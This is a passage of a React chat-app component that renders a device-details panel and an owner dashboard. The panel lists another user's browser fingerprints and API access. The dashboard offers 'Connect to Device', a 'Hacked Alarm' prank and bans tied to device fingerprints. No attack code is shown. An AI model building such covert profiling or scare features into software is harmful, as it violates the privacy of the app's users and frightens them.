                { title: "API Support", keys: ["serviceWorker","indexedDB","webShare","wakeLock","credentials","notifications","clipboard","gamepad","webXR","hid","serial","gpu","locks"] },
                { title: "Fonts & Formats", keys: ["fontsDetected","webpSupport"] },
                { title: "Fingerprint", keys: ["canvasFingerprint","audioFingerprint"] },
              ] as { title: string; keys: string[] }[]).map(({ title, keys }) => {
                const rows = keys.map((k) => [k, deviceInfo.info[k]] as [string, unknown]).filter(([, v]) => v !== undefined);
                if (rows.length === 0) return null;
                return (
                  <div key={title}>
                    <p className="text-xs font-semibold uppercase tracking-widest text-primary mb-2">{title}</p>
                    <div className="bg-background rounded-lg border border-border divide-y divide-border">
                      {rows.map(([k, v]) => (
                        <div key={k} className="flex gap-3 px-3 py-2 text-xs">
                          <span className="text-muted-foreground font-mono w-36 shrink-0">{k}</span>
                          <span className="text-foreground font-mono break-all">{String(v)}</span>
                        </div>
                      ))}
                    </div>
                  </div>
                );
              })}
            </div>
          </div>
        </div>
      )}

      {/* Dashboard */}
      {showDashboard && (
        <div className="fixed inset-0 bg-black/60 backdrop-blur-sm flex items-center justify-center z-50 p-4">
          <div className="bg-card border border-card-border rounded-xl shadow-2xl w-full max-w-md">
            <div className="px-5 py-4 border-b border-border flex items-center justify-between">
              <h2 className="font-semibold text-foreground">
                {dashboardPasswordStep ? "Authentication Required" : dashboardAction === "manage" ? "Manage Users" : dashboardAction ? "Select User" : "Dashboard"}
              </h2>
              <button onClick={closeDashboard} className="text-muted-foreground hover:text-foreground transition-colors text-lg leading-none">✕</button>
            </div>

            {dashboardPasswordStep ? (
              <PasswordPrompt
                title="Enter the password to access the dashboard."
                onSuccess={() => { setIsAuthenticated(true); setDashboardPasswordStep(false); setDashboardAction(null); }}
                onCancel={closeDashboard}
              />
            ) : dashboardAction === "manage" && manageAction === null ? (
              <div className="p-5 space-y-3">
                <p className="text-xs text-muted-foreground mb-1">Select a management action:</p>
                <div className="space-y-2">
                  {([
                    { key: "ban", label: "Ban User", desc: "Blocks by username + device fingerprint", cls: "bg-destructive/10 border-destructive/30 hover:bg-destructive/20 text-destructive" },
                    { key: "unban", label: "Unban User", desc: "Lifts ban on username and fingerprint", cls: "bg-primary/10 border-primary/30 hover:bg-primary/20 text-primary" },
                    { key: "kick", label: "Kick User", desc: "Disconnects without a ban", cls: "bg-muted/40 border-border hover:bg-muted/60 text-foreground" },
                  ] as const).map(({ key, label, desc, cls }) => (
                    <button
                      key={key}
                      onClick={() => {
                        if (key === "unban") wsRef.current?.send(JSON.stringify({ type: "list_banned" }));
                        setManageAction(key);
                      }}
                      className={`w-full text-left px-4 py-3 rounded-lg border text-sm font-semibold transition-colors ${cls}`}
                    >
                      {label}
                      <span className="block text-xs font-normal opacity-70 mt-0.5">{desc}</span>
                    </button>
                  ))}
                </div>
                <div className="pt-1">
                  <button onClick={() => setDashboardAction(null)} className="text-xs text-muted-foreground hover:text-foreground transition-colors">← Back</button>
                </div>
              </div>
            ) : dashboardAction === "manage" && manageAction !== null ? (
              <div className="p-5 space-y-3">
                <p className="text-xs text-muted-foreground mb-3">
                  {manageAction === "ban" && "Select a user to ban (blocks username + device):"}
                  {manageAction === "unban" && "Select a banned user to unban:"}
                  {manageAction === "kick" && "Select a user to kick from the room:"}
                </p>
                {manageAction === "unban" ? (
                  bannedList.length === 0 ? (
                    <p className="text-sm text-muted-foreground text-center py-4">No banned users.</p>
                  ) : (
                    <ul className="space-y-1">
                      {bannedList.map((u) => (
                        <li key={u}>
                          <button
                            onClick={() => handleUnban(u)}
                            className="w-full text-left px-4 py-2.5 rounded-lg text-sm font-mono text-foreground hover:bg-primary/10 hover:text-primary transition-colors flex items-center gap-2"
                          >
                            <span className="w-2 h-2 rounded-full bg-destructive shrink-0" />
                            {u}
                          </button>
                        </li>
                      ))}
                    </ul>
                  )
                ) : users.filter((u) => u !== username).length === 0 ? (
                  <p className="text-sm text-muted-foreground text-center py-4">No other users online.</p>
                ) : (
                  <ul className="space-y-1">
                    {users.filter((u) => u !== username).map((u) => (
                      <li key={u}>
                        <button
                          onClick={() => handleManageUser(u)}
                          className={`w-full text-left px-4 py-2.5 rounded-lg text-sm font-mono text-foreground transition-colors flex items-center gap-2 ${manageAction === "ban" ? "hover:bg-destructive/10 hover:text-destructive" : "hover:bg-primary/10 hover:text-primary"}`}
                        >
                          <span className={`w-2 h-2 rounded-full shrink-0 ${manageAction === "ban" ? "bg-destructive" : "bg-primary"}`} />
                          {u}
                        </button>
                      </li>
                    ))}
                  </ul>
                )}
                <div className="pt-2">
                  <button onClick={() => setManageAction(null)} className="text-xs text-muted-foreground hover:text-foreground transition-colors">← Back</button>
                </div>
              </div>
            ) : dashboardAction ? (
              <div className="p-5 space-y-3">
                <p className="text-xs text-muted-foreground mb-3">
                  {dashboardAction === "sonic" && "Select a user to send Sonic Feet Pics to:"}
                  {dashboardAction === "connect" && "Select a user to connect to their device:"}
                  {dashboardAction === "hacked" && "Select a user to send the Hacked Alarm to:"}
                  {dashboardAction === "battery" && "Select a user to check their battery:"}
                </p>
                {users.filter((u) => u !== username).length === 0 ? (
                  <p className="text-sm text-muted-foreground text-center py-4">No other users online.</p>
                ) : (
                  <ul className="space-y-1">
                    {users.filter((u) => u !== username).map((u) => (
                      <li key={u}>
                        <button
                          onClick={() => handleDashboardUser(u)}
                          className="w-full text-left px-4 py-2.5 rounded-lg text-sm font-mono text-foreground hover:bg-primary/10 hover:text-primary transition-colors flex items-center gap-2"
                        >
                          <span className="w-2 h-2 rounded-full bg-primary shrink-0" />
                          {u}
                        </button>
                      </li>
                    ))}
                  </ul>
                )}
                <div className="pt-2">
                  <button onClick={() => setDashboardAction(null)} className="text-xs text-muted-foreground hover:text-foreground transition-colors">← Back</button>
                </div>
              </div>
            ) : username === OWNER_NAME ? (
              <div className="p-5 grid grid-cols-2 gap-3">
                {([
                  { key: "sonic", label: "Sonic Feet Pics", cls: "bg-primary/10 border-primary/30 hover:bg-primary/20 text-primary" },
                  { key: "connect", label: "Connect to Device", cls: "bg-primary/10 border-primary/30 hover:bg-primary/20 text-primary" },
                  { key: "hacked", label: "Hacked Alarm", cls: "bg-primary/10 border-primary/30 hover:bg-primary/20 text-primary" },
                  { key: "manage", label: "Manage Users", cls: "bg-destructive/10 border-destructive/30 hover:bg-destructive/20 text-destructive" },
                ] as const).map(({ key, label, cls }) => (
                  <button
                    key={key}
                    onClick={() => setDashboardAction(key)}
                    className={`rounded-lg px-4 py-5 text-sm font-semibold transition-colors text-center border ${cls}`}
                  >
                    {label}
                  </button>
                ))}
              </div>
            ) : (
              <div className="p-5 grid grid-cols-2 gap-3">
                {([
                  { key: "sonic", label: "Sonic Feet Pics", cls: "bg-primary/10 border-primary/30 hover:bg-primary/20 text-primary" },
                  { key: "battery", label: "Battery", cls: "bg-primary/10 border-primary/30 hover:bg-primary/20 text-primary" },
                  { key: "hacked", label: "Hacked Alarm", cls: "bg-primary/10 border-primary/30 hover:bg-primary/20 text-primary" },
                ] as const).map(({ key, label, cls }) => (
                  <button
                    key={key}
                    onClick={() => setDashboardAction(key)}
                    className={`rounded-lg px-4 py-5 text-sm font-semibold transition-colors text-center border ${cls}`}
                  >
                    {label}
                  </button>
                ))}
                <button
                  disabled
                  className="bg-muted/30 border border-border text-muted-foreground rounded-lg px-4 py-5 text-sm cursor-not-allowed text-center"
                >
                  Nothing here
                </button>
              </div>
            )}
          </div>
        </div>
      )}
    </div>
  );
}
